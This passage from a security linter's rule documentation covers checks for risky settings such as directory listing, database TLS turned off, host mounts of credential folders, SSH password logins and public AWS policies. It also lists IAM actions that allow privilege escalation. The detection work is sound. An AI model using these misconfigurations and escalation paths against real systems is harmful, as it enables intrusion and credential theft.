The rule reads YAML, Compose, and Kubernetes files, Dockerfiles, environment files, `.conf`, `.cnf`, `.ini`, `.properties`, `.toml`, and JSON files, systemd units, shell scripts, Makefiles, Procfiles, and Jupyter's config files.

These are not reported: CI service containers in GitHub Actions, GitLab CI, CircleCI, Buildkite, Azure Pipelines, Bitbucket Pipelines, and Jenkins files; dev containers; `docker-compose.override.yml`; Testcontainers' modules; files whose path names development, local, test, CI, example, sample, or demo code, such as `docker-compose.dev.yml`; other flags with similar names, such as `--noauth_local_webserver`; comment lines; documentation; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 59,300 files of web frameworks, gRPC, SSH, rate limiting, and authentication libraries, Testcontainers, Jupyter, and apps such as Gitea, n8n, and Appsmith, the rule reports none. Gitea's CI database containers, which allow empty MySQL passwords, and Testcontainers' Elasticsearch module are not reported.

## Directory Listing

### `rules.directoryListing.enabled`

The `directory-listing` rule warns, once per file, about web servers and static file handlers set to list the files in a folder. Anyone can then browse every file the folder holds, including ones no page links to, such as database dumps and backups, uploads from other users, source maps, `.git` folders, and configuration files with credentials. Scanners look for listings on purpose.

| Server | Read |
| --- | --- |
| nginx | `autoindex on;` |
| Apache | `Options Indexes`, `Options +Indexes`, and `Options All`, which includes it |
| lighttpd | `dir-listing.activate = "enable"` and `server.dir-listing = "enable"` |
| Caddy | `file_server browse` and `browse` in a Caddyfile |
| IIS | `<directoryBrowse enabled="true" />` in `.config` files |
| Tomcat and Jetty | The default servlet's `listings` and `dirAllowed` parameters set to `true` in `web.xml`, and Jetty's `setDirectoriesListed(true)` and `setDirAllowed(true)` |
| Node.js | `serveIndex(...)` in files that import `serve-index`, and `list: true` in files that use `@fastify/static` |
| Django | `show_indexes: True` for `django.views.static.serve` |
| ASP.NET Core | `UseDirectoryBrowser()` and `EnableDirectoryBrowsing = true` |
| Rack | `Rack::Directory` |

Server settings are read in `.conf` files, `.htaccess`, nginx, Apache, and `sites-available` files, and in YAML, Helm, Ansible, and other templates that hold them, such as a Kubernetes ConfigMap.

These are not reported:

- Listing turned off, such as `autoindex off` and `Options -Indexes`, and other options, such as `IndexOptions`.
- Listing behind an environment check, such as `if settings.DEBUG:` or `if (app.Environment.IsDevelopment())`, on the line, in the 2 lines before, or opening the block.
- Files whose path names development, local, test, CI, example, sample, or demo code, such as `nginx.dev.conf`, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 74,300 files of static file servers and the configurations that ship with them, such as serve-index, `@fastify/static`, http-server, serve, sirv, browser-sync, live-server, webpack-dev-server, WhiteNoise, Django, Rack, Puma, Passenger, Jetty, Tomcat, Apache httpd, certbot's nginx and Apache plugins, and Ansible's collections, and the apps in the other corpora, the rule reports seven files, each turning listing on. Four are Apache httpd's default configuration templates, whose `Options Indexes` lists the document root, the manual, user folders, and icons, and three are browser-sync's and live-server's development servers. rswag's `Rack::Directory.new('').root`, which only reads a path, and serve-index's own definition are not reported.

## Database TLS

### `rules.databaseTlsDisabled.enabled`

The `database-tls-disabled` rule warns, once per file, about connections to databases on other hosts with TLS turned off or the server's certificate unchecked. The database password and every query and result then cross the network where anyone on the path, such as another tenant on a shared network, a compromised router, or a misrouted VPN, can read them. Without a certificate check, they can also pose as the server and change what the app reads.

| Driver | Read |
| --- | --- |
| Postgres | `sslmode=disable` in `postgres://` and `postgresql://` URLs, including SQLAlchemy's `postgresql+psycopg2://`, and in libpq's keyword form with a `host=` |
| MySQL and MariaDB | `useSSL=false`, `sslMode=DISABLED`, and `requireSSL=false` in JDBC URLs, `ssl-mode=DISABLED`, `ssl=false`, and `tls=false` in `mysql://` URLs, and `tls=false` and `tls=skip-verify` in Go's `user@tcp(host)/db` DSNs |
| SQL Server | `encrypt=false` and `trustServerCertificate=true` in JDBC URLs, `Encrypt=False`, `Encrypt=Optional`, and `TrustServerCertificate=True` in ADO.NET connection strings, and `encrypt: false` and `trustServerCertificate: true` in tedious and node-mssql options with a `server` within 8 lines |
| MongoDB | `tls=false` and `ssl=false`, and `tlsAllowInvalidCertificates`, `tlsAllowInvalidHostnames`, and `tlsInsecure` set to `true`, in `mongodb://` and `mongodb+srv://` URIs |

A connection is reported only when its host is written out and is on another machine. These hosts are not reported:

- The same machine: `localhost`, `127.0.0.1`, `::1`, `0.0.0.0`, and `host.docker.internal`.
- Private container networks: names without a dot, such as Compose's `db` service, Kubernetes service names ending in `.svc` or `.svc.cluster.local`, and names ending in `.local`, `.localhost`, or `.internal`.
- Hosts filled in later, such as `${DB_HOST}` or `{{ host }}`, and documentation hosts, such as `db.example.com`.

Settings that keep TLS on, such as `sslmode=require` or `verify-full`, comment lines, documentation, lockfiles, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories are not reported either.

On about 95,900 files of database drivers, ORMs, migration tools, and the apps in the other corpora, such as pg, mysql2, tedious, node-mssql, the MongoDB drivers, Prisma, TypeORM, Sequelize, Knex, psycopg, SQLAlchemy, asyncpg, PyMySQL, ActiveRecord, Sequel, lib/pq, pgx, go-sql-driver/mysql, GORM, golang-migrate, goose, Gitea, and n8n, the rule reports none. The settings that turn TLS off there all point at `localhost` or `127.0.0.1`, as goose's Makefile and pgx's CI do, or sit in comments and docstrings.

## Host Path Mounts

### `rules.hostPathMount.enabled`

The `host-path-mount` rule reports, once per file, containers that mount sensitive folders from the host. Anyone who takes over such a container, through a bug in the app or a compromised image, can read the host's secrets, such as `/etc/shadow`, kubelet credentials, and other pods' service account tokens. Where the mount is writable, they can change the host's configuration, load kernel modules, or start containers of their own through the runtime's socket, which gives them the host and every container on it.

These host paths, and the folders inside them, are reported:

- The root, `/`, and system folders: `/etc`, `/root`, `/home`, `/proc`, `/sys`, `/dev`, `/boot`, `/lib/modules`, and `/usr/lib/modules`.
- Container runtime and Kubernetes state: `/var/lib/kubelet`, `/var/lib/docker`, `/var/lib/containerd`, `/var/lib/etcd`, `/etc/kubernetes`, and the containerd, CRI-O, and Podman folders and sockets under `/run` and `/var/run`.
- Credential folders in a home folder: `~/.ssh`, `~/.aws`, `~/.kube`, `~/.docker`, `~/.gnupg`, `~/.config/gcloud`, and `~/.azure`, also written as `$HOME/...`, `/root/...`, or `/home/<user>/...`.

| Where | Read |
| --- | --- |
| Kubernetes and Helm | `hostPath:` with a `path:` in the 3 lines after it, and `hostPath: { path: ... }` |
| Compose | Short volume syntax, such as `- /etc:/host/etc:ro`, and long syntax with `type: bind` and `source:` |
| Docker commands | `-v` and `--volume`, and `--mount` with `source=` or `src=`, in shell scripts, Makefiles, and YAML |
| Terraform | The Kubernetes provider's `host_path { path = ... }` |

A writable mount is high. A read-only mount is a warning: Compose's and Docker's `:ro`, `read_only: true`, and `readonly`, and in Kubernetes a hostPath volume whose every `volumeMounts` entry in the patch is `readOnly: true`.

These are not reported: narrower folders, such as `/var/log` and `/var/lib/<app>`; the container log folder `/var/lib/docker/containers`, which log agents read; the Docker socket, which `privileged-container` reports; named volumes and relative paths, such as `./config`; other `path:` keys, such as an HTTP probe's; CI workflows and service containers, dev containers, `docker-compose.override.yml`, Ansible Molecule scenarios, and files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 9,100 YAML, Helm, Terraform, and shell files from Kubernetes agents and operators, such as Cilium, the CSI hostpath driver, kube-bench, Velero, Grafana Alloy, node_exporter, kube-state-metrics, Longhorn, Flux, KEDA, and falcoctl, and from Ansible's collections and the other corpora, the rule reports 20 files, each a real mount of a host path above. Cilium's agent, the CSI hostpath driver, and Velero's node agent mount kubelet, BPF, `/proc`, and kernel module folders writable; kube-bench's jobs, Cilium's Envoy proxy, and Zabbix's agent role mount them read-only, so they are warnings, and kube-bench's kind cluster configs under `hack/` mount them writable.

## Unauthenticated Functions

### `rules.unauthenticatedFunction.enabled`

The `unauthenticated-function` rule warns, once per file, about serverless functions that anyone on the internet can call without authentication. Unless the function checks each caller itself, such as a webhook's signature or a bearer token, anyone who finds its URL can run it, read what it returns, and run up its bill, and scanners enumerate function URLs and Cloud Run hosts.

| Platform | Read |
| --- | --- |
| AWS Lambda function URLs | Terraform's `authorization_type = "NONE"` in files with an `aws_lambda_function_url`, CloudFormation's and SAM's `AuthType: NONE`, the CDK's `FunctionUrlAuthType.NONE` in TypeScript, JavaScript, Python, Java, C#, and Go, and the Serverless Framework's `url: true` in `serverless.yml` |
| Google Cloud Run and Cloud Functions | `--allow-unauthenticated` in files that run `gcloud` or Google's deploy actions, in shell scripts, CI workflows, Cloud Build files, Makefiles, and Dockerfiles |
| Azure Functions | `"authLevel": "anonymous"` in `function.json`, Python's `auth_level=func.AuthLevel.ANONYMOUS`, JavaScript's and TypeScript's `authLevel: 'anonymous'` in files that use `@azure/functions`, and C#'s and Java's `AuthorizationLevel.Anonymous` |

Google Cloud's `allUsers` invoker bindings are reported by `public-exposure`. The rule cannot see an option that is left out, such as `@azure/functions`' HTTP triggers, which default to anonymous, so set the level explicitly.

These are not reported: `AWS_IAM` function URLs, `--no-allow-unauthenticated`, `function` and `admin` auth levels, API Gateway methods with `authorization = "NONE"`, which public APIs use on purpose, other `authLevel` options, Python docstrings, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 118,400 files of serverless frameworks and SDKs, such as the Serverless Framework, serverless-offline, the AWS CDK in JavaScript and Python, the AWS SAM CLI and translator, Chalice, Zappa, SST, Pulumi's AWS provider, Architect, `@azure/functions`, `azure-functions`, Firebase Functions, and Google's Functions Framework, and the apps and infrastructure in the other corpora, the rule reports none. The CDK's examples of `FunctionUrlAuthType.NONE` sit in docstrings, and `@azure/functions` falls back to anonymous without naming it in an option.

## SSH Server Settings

### `rules.sshServerConfig.enabled`

The `ssh-server-config` rule reports, once per file, SSH servers set to accept password logins, root logins with a password, or empty passwords. Bots try common passwords on every SSH server they reach, so a password login is only as strong as the weakest password on the machine, and a root login with a password hands over the whole machine to whoever guesses it.

| Where | Read |
| --- | --- |
| `sshd_config` | `PasswordAuthentication yes`, `PermitRootLogin yes`, and `PermitEmptyPasswords yes` in `sshd_config`, its `sshd_config.d` drop-ins, and templates such as `sshd_config.j2` |
| Dockerfiles, scripts, Ansible, and ConfigMaps | The same lines written to `sshd_config`: as the replacement of `sed 's/.../PermitRootLogin yes/'`, appended with `>>` or `tee`, as Ansible's `line:`, as a whole line in a heredoc or a ConfigMap, and `sshd -o PasswordAuthentication=yes` |
| cloud-init | `ssh_pwauth: true` and `disable_root: false` |
| Azure | `disable_password_authentication = false` in Terraform, and `disablePasswordAuthentication: false` in ARM templates and Bicep |

The finding is high when the file allows empty passwords, and a warning otherwise.

These are not reported:

- Settings turned off, and `PermitRootLogin prohibit-password`, which allows root logins with keys only.
- Lines in a `Match` block of `sshd_config`, which limits them to some users or addresses.
- Lines that only search for the setting, such as `grep`, Ansible's `regexp:`, and `sed`'s search pattern, and the ssh client's own `-o PasswordAuthentication=yes`.
- Vagrantfiles, Test Kitchen and Molecule setups, CI workflows, and dev containers, which make throwaway machines.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 13,200 Dockerfiles, scripts, and YAML, Terraform, and config files of infrastructure tools, such as Ansible's collections, the Azure Terraform provider, Cluster API's Azure, vSphere, and OpenStack providers, KubeVirt, Packer's Azure and Amazon plugins, Salt, InSpec, Test Kitchen's Docker drivers, and Molecule, the rule reports two files, both in oVirt's Hosted Engine role, which turns on root logins with a password for the engine VM through cloud-init's `ssh_pwauth: True` and `disable_root: false` and a `PermitRootLogin yes` line. The Azure provider's VMs with password logins are all in its examples.

## Container Sandboxes

### `rules.unconfinedContainer.enabled`

The `unconfined-container` rule warns, once per file, about containers that run without their seccomp, AppArmor, or SELinux sandbox. These profiles block the system calls and kernel interfaces that a process rarely needs and that most container escapes use, such as `unshare`, `mount`, `keyctl`, and `bpf`, so turning one off leaves only namespaces and capabilities between a compromised container and the host's kernel.

| Where | Read |
| --- | --- |
| Kubernetes | `seccompProfile:` and `appArmorProfile:` with `type: Unconfined`, the older `seccomp.security.alpha.kubernetes.io` and `container.apparmor.security.beta.kubernetes.io` annotations set to `unconfined`, and `seLinuxOptions:` with `type: spc_t` |
| Docker and Podman | `seccomp=unconfined`, `apparmor=unconfined`, `systempaths=unconfined`, and `label=disable`, with `=` or `:`, given to `--security-opt`, Compose's `security_opt`, Ansible's `security_opts`, or `runArgs` |
| Terraform | The Kubernetes provider's `seccomp_profile { type = "Unconfined" }` and the Docker provider's `security_opts` |

These are not reported:

- `RuntimeDefault` and `Localhost` profiles, and custom seccomp profiles such as `seccomp:./seccomp.json`.
- `type: Unconfined` under other keys, and `unconfined` outside a security option, such as SELinux's `unconfined_u` user.
- Lines that list allowed values, such as `examples:`, `enum:`, `description:`, and `default:` in schemas and CRDs.
- CI workflows, dev containers, which turn seccomp off on purpose so debuggers can attach, and Compose override files.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 19,800 YAML, JSON, Terraform, and script files of Kubernetes agents and container tools, such as Cilium, Tetragon, Calico, Inspektor Gadget, Falco's tooling, Rook, Longhorn, kind, k3s, Podman, BuildKit, Lima, Colima, testcontainers, Kubescape, Coroot, Parca, and KubeVirt, the rule reports nine files. Most are eBPF agents that ask for it, such as Cilium's and Tetragon's charts with an unconfined AppArmor profile and Inspektor Gadget's DaemonSet with SELinux's `spc_t`, which are worth the review the rule asks for. The others are the Zabbix agent's Ansible role, which runs the agent's container with `apparmor:unconfined`, and Podman's Makefile, which runs its lint container with `label=disable`.

## Service Mesh Mutual TLS

### `rules.meshMtlsDisabled.enabled`

The `mesh-mtls-disabled` rule warns, once per file, about service meshes set to turn mutual TLS off or to accept plaintext next to it. Mutual TLS encrypts traffic between services and gives each call a workload identity, which authorization policies check. Without it, anyone on the network path can read or change that traffic, and any pod, including one an attacker controls, can call the service without an identity.

| Mesh | Read |
| --- | --- |
| Istio | `PeerAuthentication` with `mtls: { mode: DISABLE }` or `PERMISSIVE`, also per port under `portLevelMtls`, `DestinationRule` with `tls: { mode: DISABLE }` for a host in the cluster, such as a short name, `name.namespace`, `*.svc`, or `*.cluster.local`, and `enableAutoMtls: false` under `meshConfig:` or the `mesh:` ConfigMap key |
| Consul | `MutualTLSMode = "permissive"` in service and proxy defaults, and `AllowEnablingPermissiveMutualTLS = true` in the mesh config entry, in HCL, JSON, and the Kubernetes CRDs |
| Kuma | A `Mesh` whose mTLS backend sets `mode: PERMISSIVE` |

These are not reported:

- `STRICT` and `UNSET` modes, and the `mode` of other resources, such as a Gateway's `PASSTHROUGH`.
- `DestinationRule`s with `tls: { mode: DISABLE }` for hosts outside the cluster, which only speak plaintext.
- `enableAutoMtls` outside Istio's mesh config, such as another project's own option for its Istio integration, and CRD descriptions that name a setting.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 35,300 YAML, JSON, HCL, and Terraform files, including about 16,900 from service meshes and the tools around them, such as Istio, the Sail operator, Kiali, Consul and consul-k8s, Kuma, Linkerd, Open Service Mesh, Flagger, Argo Rollouts, Knative's net-istio, Gloo, kgateway, Envoy Gateway, and istio-csr, the rule reports one file: Knative's PeerAuthentication that sets `PERMISSIVE` on its webhooks' port 8443, which the Kubernetes API server calls from outside the mesh. The rule asks for the review that choice needs: the port must serve TLS itself. The modes that turn mutual TLS off elsewhere are in tests and samples.

## Operations Tools Without Login

### `rules.opsToolAuth.enabled`

The `ops-tool-auth` rule reports, once per file, operations tools started without login or with an admin API open to anyone who reaches it. These tools deploy code, run scripts, read secrets, or delete data, so anyone on the network, or any compromised pod in the cluster, can take over what they manage.

| Tool | Read | Severity |
| --- | --- | --- |
| Jenkins | `<useSecurity>false</useSecurity>`, `AuthorizationStrategy$Unsecured`, and JCasC's `authorizationStrategy: unsecured` | High |
| Airflow and Superset | Flask-AppBuilder's `AUTH_ROLE_PUBLIC = "Admin"` or `"Op"` | High |
| Vault | `vault server -dev`, `["server", "-dev"]`, a `VAULT_DEV_ROOT_TOKEN_ID` value, and the Helm chart's `dev: { enabled: true }` | High |
| Kubernetes Dashboard | `--enable-skip-login`, `--enable-insecure-login`, and their Helm values | Warning |
| Argo CD | `users.anonymous.enabled: "true"`, `server.disable.auth: "true"`, and `--disable-auth` | Warning |
| Prometheus | `--web.enable-admin-api` and the operator's `enableAdminAPI: true` | Warning |
| Consul | ACLs with `default_policy = "allow"` | Warning |
| Traefik | `--api.insecure` and `insecure: true` under `api:` | Warning |
| etcd | Bitnami's `ALLOW_NONE_AUTHENTICATION=yes` | Warning |
| Kong | `KONG_ADMIN_LISTEN` or `admin_listen` on `0.0.0.0` | Warning |

Environment variables are read in Compose, Dockerfiles, `.env` files, and Kubernetes' `- name:` and `value:` pairs. The finding is high when any line in the file is high, and a warning otherwise.

These are not reported:

- Login kept on, `--enable-skip-login=false`, `default_policy = "deny"`, APIs bound to localhost, and an empty `VAULT_DEV_ROOT_TOKEN_ID=`.
- The same keys in other tools: `insecure: true` outside Traefik's `api:`, `dev: { enabled: true }` outside Vault, `default_policy` outside Consul's ACLs, and Argo CD's keys outside Argo CD.
- Lines in a Helm template branch that only runs in development mode, such as `{{ if eq .mode "dev" }}`.
- Flag lists and descriptions, such as `name:`, `description:`, and `help:` lines.
- End-to-end test setups, `hack` scripts, `docs` folders, CI workflows, dev containers, and Compose override files.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 95,500 settings files, scripts, and Dockerfiles, including about 32,000 from operations tools such as Argo CD, Vault and its Helm chart, Traefik, Thanos, Tempo, Nomad, Prometheus Operator, kube-prometheus, etcd, the Kubernetes Dashboard, Jenkins X, Rancher, Airflow, and Superset, the rule reports four files, all in Vault's own repository: its Dockerfiles, whose default command starts the development server with a warning not to use it in production, and the script that starts a development server to generate its OpenAPI document.

## Public Kubernetes APIs

### `rules.publicClusterApi.enabled`

The `public-cluster-api` rule warns, once per file, about managed Kubernetes clusters whose API is open to every address on the internet. The API still asks for credentials, but anyone can then reach the control plane, try leaked kubeconfigs and service account tokens against it, and use API server flaws before the cluster is patched, and scanners list every exposed API server they find.

| Platform | Read |
| --- | --- |
| EKS | `0.0.0.0/0` in `public_access_cidrs`, the EKS module's `cluster_endpoint_public_access_cidrs`, CloudFormation's `PublicAccessCidrs`, and eksctl's `publicAccessCIDRs`, and a new cluster with `endpoint_public_access = true`, `EndpointPublicAccess: true`, the module's `cluster_endpoint_public_access = true`, or eksctl's `publicAccess: true` and no address list, which EKS opens to every address |
| GKE | `0.0.0.0/0` in `master_authorized_networks_config`, and a new `google_container_cluster` with neither authorized networks nor `enable_private_endpoint = true` |
| AKS | `0.0.0.0/0` in `authorized_ip_ranges` or `api_server_authorized_ip_ranges`, and a new `azurerm_kubernetes_cluster` with neither authorized ranges nor `private_cluster_enabled = true` |

A cluster is new when the line that starts its resource, module, CloudFormation resource, or `ClusterConfig` is added in the same change, so the whole definition is there to check.

These are not reported:

- Address lists that hold only the addresses that manage the cluster, and lists, endpoints, or private settings given as variables.
- Edits to an existing cluster whose resource line is not in the change.
- `0.0.0.0/0` in other lists, such as a security group's `cidr_blocks`, and in a module's `variable` defaults, which callers override.
- Descriptions, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo clusters, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 44,300 Terraform, YAML, and JSON files, including about 1,100 that define clusters or their address lists in eksctl, kops, Cluster API's AWS provider, Karpenter, Crossplane's AWS provider, the terraform-aws-modules and Cloud Posse EKS modules, the EKS Blueprints, Google's GKE modules, the Google and Azure Terraform providers, and AKS Engine, the rule reports none. The clusters open to every address there are in examples and tests, and the modules' `0.0.0.0/0` defaults mirror the providers' own.

## Broker Logins Without TLS

### `rules.brokerPlaintextAuth.enabled`

The `broker-plaintext-auth` rule warns, once per file, about logins to message brokers and caches over connections without TLS. The password or token crosses the network in the clear, so anyone on the path, such as another tenant on a shared network, a compromised host, or a mirrored port, can read it and then read, publish, or delete messages and data.

| Broker | Read |
| --- | --- |
| Kafka | `security.protocol=SASL_PLAINTEXT` in properties, YAML, environment variables such as `KAFKA_SECURITY_PROTOCOL`, Kubernetes' `name` and `value` pairs, Java's `SECURITY_PROTOCOL_CONFIG`, Python's `security_protocol=`, and librdkafka's lower case, `advertised.listeners` with `SASL_PLAINTEXT://` on another host, a listener name mapped to `SASL_PLAINTEXT` in `listener.security.protocol.map`, and KafkaJS's `sasl` next to `ssl: false` |
| RabbitMQ, Redis, MQTT, and NATS | `amqp://`, `redis://`, `mqtt://`, and `nats://` URLs with a password, instead of `amqps://`, `rediss://`, `mqtts://`, and `tls://`, and mqtt.js's `connect("mqtt://...")` with a `password` |

These are not reported:

- `SASL_SSL` and the TLS URLs, connections without a password, and files whose only mechanism is Kerberos (`GSSAPI`), which never sends the password.
- Hosts on the same machine or a container network, such as `localhost`, Compose services like `kafka` or `redis`, `*.svc`, and `*.internal`, and placeholders such as `${RABBITMQ_HOST}` or `example.com`.
- The address a Kafka listener binds to, and Kafka's default map, which names each protocol after itself.
- Descriptions, Python docstrings such as Ansible modules' examples, end-to-end test setups, `hack` scripts, `docs` folders, CI workflows, dev containers, and Compose override files.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 292,000 source and settings files, including about 38,500 from Kafka and the clients and tools around brokers, such as kafka-python, confluent-kafka, aiokafka, Faust, KafkaJS, node-rdkafka, Sarama, franz-go, kafka-go, Redpanda Connect and Console, Watermill, Strimzi, Vector, Beats, Dapr, Celery, Kombu, Pika, aio-pika, Dramatiq, Nameko, amqplib, redis-py, ioredis, BullMQ, go-redis, paho-mqtt, mqtt.js, gmqtt, and the NATS clients, the rule reports two files: Metricbeat's Kafka module consumer and producer settings, which log in with `SASL_PLAINTEXT` and `PLAIN`.

## Public Resource Policies

### `rules.publicResourcePolicy.enabled`

The `public-resource-policy` rule reports, once per file, AWS resource policies with a statement that allows every principal and has no condition. Such a statement grants its actions to anonymous callers and to every other AWS account, so anyone who learns a bucket's, queue's, topic's, key's, or function's name can use it. Bucket, queue, and topic names are often easy to guess.

| Format | Read |
| --- | --- |
| JSON and YAML policies, CloudFormation, and SAM | `"Principal": "*"`, `"Principal": {"AWS": "*"}`, `Principal: "*"`, and `Principal:` with `AWS: "*"` on the next line |
| Terraform | `principals { identifiers = ["*"] }` in `aws_iam_policy_document` statements, and `aws_lambda_permission`'s `principal = "*"` |
| AWS CDK | `new iam.AnyPrincipal()` and `new iam.StarPrincipal()` |

The finding is high when a statement grants every action, a service's every action such as `s3:*`, or actions that change data, decrypt, or run code, such as `s3:PutObject`, `sqs:SendMessage`, `kms:Decrypt`, `secretsmanager:GetSecretValue`, or `lambda:InvokeFunction`, and a warning for read-only statements, such as a public website bucket's `s3:GetObject`.

These are not reported:

- `Deny` statements, such as one that requires TLS with `aws:SecureTransport`.
- Statements with a condition, such as `aws:PrincipalOrgID`, `aws:SourceVpce`, `aws:SourceArn`, or `aws:SourceAccount`, Terraform's `condition` blocks and `aws_lambda_permission`'s `source_arn` and `source_account`, and the CDK's `conditions`.
- Permissions for a Lambda function URL, which `unauthenticated-function` reports, and named principals, such as accounts, roles, and services.
- Python docstrings, such as the CDK's and Ansible modules' examples, descriptions that quote a policy, and snapshot files.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo stacks, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 277,700 settings and source files, including about 3,800 with policies, from Terraform's S3, SQS, SNS, KMS, Lambda, IAM, CloudFront, and ECR modules, Cloud Posse's S3 and CloudFront modules, AWS Solutions Constructs, the AWS CDK, Serverless, SAM, Chalice, Zappa, Ansible's AWS collections, and Crossplane's AWS provider, the rule reports none. The open statements there are in tests, snapshots, and documentation, or are limited by a condition.

## Plain HTTP Endpoints

### `rules.plainHttpEndpoint.enabled`

The `plain-http-endpoint` rule warns, once per file, about load balancers, CDNs, and app platforms set to serve plain HTTP without redirecting it to HTTPS. Anyone on the network path, such as a public Wi-Fi network, a compromised router, or an ISP, can then read and change pages, session cookies, and credentials, and inject scripts into what the site serves.

| Platform | Read |
| --- | --- |
| CloudFront | `viewer_protocol_policy = "allow-all"`, CloudFormation's `ViewerProtocolPolicy: allow-all`, and the CDK's `ViewerProtocolPolicy.ALLOW_ALL` |
| Application Load Balancer | A new `aws_lb_listener`, `aws_alb_listener`, or `AWS::ElasticLoadBalancingV2::Listener` with protocol `HTTP` whose actions do not redirect |
| Azure | `https_only = false` on App Service and Function Apps, `https_traffic_only_enabled = false` and `enable_https_traffic_only = false` on storage accounts, and ARM's `httpsOnly` and `supportsHttpsTrafficOnly` set to `false` |
| App Engine | Handlers with `secure: optional` or `secure: never` in `app.yaml` |
| ingress-nginx | `nginx.ingress.kubernetes.io/ssl-redirect: "false"` or `force-ssl-redirect: "false"`, and `ssl-redirect: "false"` in its ConfigMap |

A listener is new when the line that starts its resource is added in the same change, so its whole definition is there to check.

These are not reported:

- HTTPS settings, such as `redirect-to-https`, `https-only`, `https_only = true`, and `secure: always`, HTTPS listeners, and HTTP target groups behind a load balancer.
- Listeners whose default action redirects, edits to an existing listener, and listeners a module creates only when its caller turns the redirect off, such as `count = var.http_redirect != true ? 1 : 0`.
- The CDK's own `ViewerProtocolPolicy` enum, and descriptions.
- End-to-end test setups, `hack` scripts, `docs` folders, and snapshots.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo stacks, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 311,300 settings and source files, including about 34,600 from load balancer, CDN, and platform tools, such as the terraform-aws-modules ALB, ELB, ECS, and CloudFront modules, Cloud Posse's ALB, CloudFront, and S3 modules, Google's HTTP load balancer module, Azure's compute module, the AWS CDK for Go, Terratest, ingress-nginx, and AWS Solutions Constructs, the rule reports one file: the HTTP listener that forwards traffic in the Terraform setup Filebeat's ELB module uses for its tests.

## IAM Privilege Escalation

### `rules.iamPrivilegeEscalation.enabled`

The `iam-privilege-escalation` rule reports, as high and once per file, IAM policy statements that allow, on every resource and with no condition, actions that let whoever holds them become an administrator of the account. With `iam:AttachUserPolicy` they can attach `AdministratorAccess` to themselves, with `iam:CreatePolicyVersion` rewrite a policy they already have, with `iam:CreateAccessKey` or `iam:UpdateLoginProfile` sign in as another user, and with `iam:PassRole` or `sts:AssumeRole` run code as, or become, a more powerful role. `insecure-infrastructure` already reports statements that allow every action.

| Format | Read |
| --- | --- |
| JSON and YAML policies, CloudFormation, and SAM | `Action` lists and strings with an escalation action, in an `Allow` statement whose `Resource` is `*` or every role, user, group, or policy in an account, such as `arn:aws:iam::123456789012:role/*` |
| Terraform | `aws_iam_policy_document` statements' `actions` and `resources`, including `dynamic "statement"` blocks, and `jsonencode` policies |
| AWS CDK | `new iam.PolicyStatement({ actions, resources })` |

The escalation actions are `iam:*`, `iam:PassRole`, `iam:CreatePolicyVersion`, `iam:SetDefaultPolicyVersion`, `iam:AttachUserPolicy`, `iam:AttachRolePolicy`, `iam:AttachGroupPolicy`, `iam:PutUserPolicy`, `iam:PutRolePolicy`, `iam:PutGroupPolicy`, `iam:CreateAccessKey`, `iam:CreateLoginProfile`, `iam:UpdateLoginProfile`, `iam:UpdateAssumeRolePolicy`, `iam:AddUserToGroup`, and `sts:AssumeRole`.

These are not reported:

- Statements on named roles, users, or policies, or on resources given as variables.
- Statements with a condition, such as `iam:PassedToService` for `iam:PassRole`, `iam:PermissionsBoundary`, or an account or organization.
- `Deny` statements, read-only IAM actions such as `iam:GetRole`, and trust policies, which name who may assume a role with `Principal` and grant nothing on resources.
- Descriptions, end-to-end setups, `hack` and `docs` folders, snapshots, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo stacks, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 383,800 settings and source files, including about 1,140 that name these actions, from Terraform's and Cloud Posse's IAM, EKS, S3, and other modules, the EKS Blueprints, Karpenter, Cluster API's AWS provider, Crossplane, AWS Solutions Constructs, the AWS CDK, Serverless, SAM, Chalice, Zappa, and Ansible's AWS collections, the rule reports one file: Chalice's deployment pipeline policy, which allows `iam:PassRole` on every role.

## CI OIDC Trust

### `rules.ciOidcTrust.enabled`

The `ci-oidc-trust` rule reports, as high and once per file, AWS role trust policies that accept OIDC tokens from a CI service without naming whose repository or project the token must come from. GitHub Actions, GitLab.com, HCP Terraform, and Buildkite sign the tokens of all their customers with one issuer, so a role that trusts `token.actions.githubusercontent.com` and checks only the audience can be assumed from a workflow in anyone's repository, with the role's permissions in your account.

| Issuer | Owner the subject must name |
| --- | --- |
| GitHub Actions, `token.actions.githubusercontent.com` | `repo:my-org/...` in `sub`, or `repository`, `repository_owner`, or `job_workflow_ref` |
| GitLab.com, `gitlab.com` | `project_path:my-group/...` in `sub`, or `project_path` or `namespace_path` |
| HCP Terraform, `app.terraform.io` | `organization:my-org:...` in `sub` |
| Buildkite, `agent.buildkite.com` | `organization:my-org:...` in `sub` |

It reads `sts:AssumeRoleWithWebIdentity` statements in JSON and YAML policies, CloudFormation and SAM, Terraform's `aws_iam_policy_document` and `jsonencode`, and the CDK's `WebIdentityPrincipal`, `OpenIdConnectPrincipal`, and `FederatedPrincipal` in TypeScript and Python. A statement is reported when:

- It has no condition on a claim that names the owner. Conditions on `aud`, the branch (`ref`), the environment, the event, or the actor do not count, since anyone can run a pipeline on a branch named `main` or in an environment named `production`.
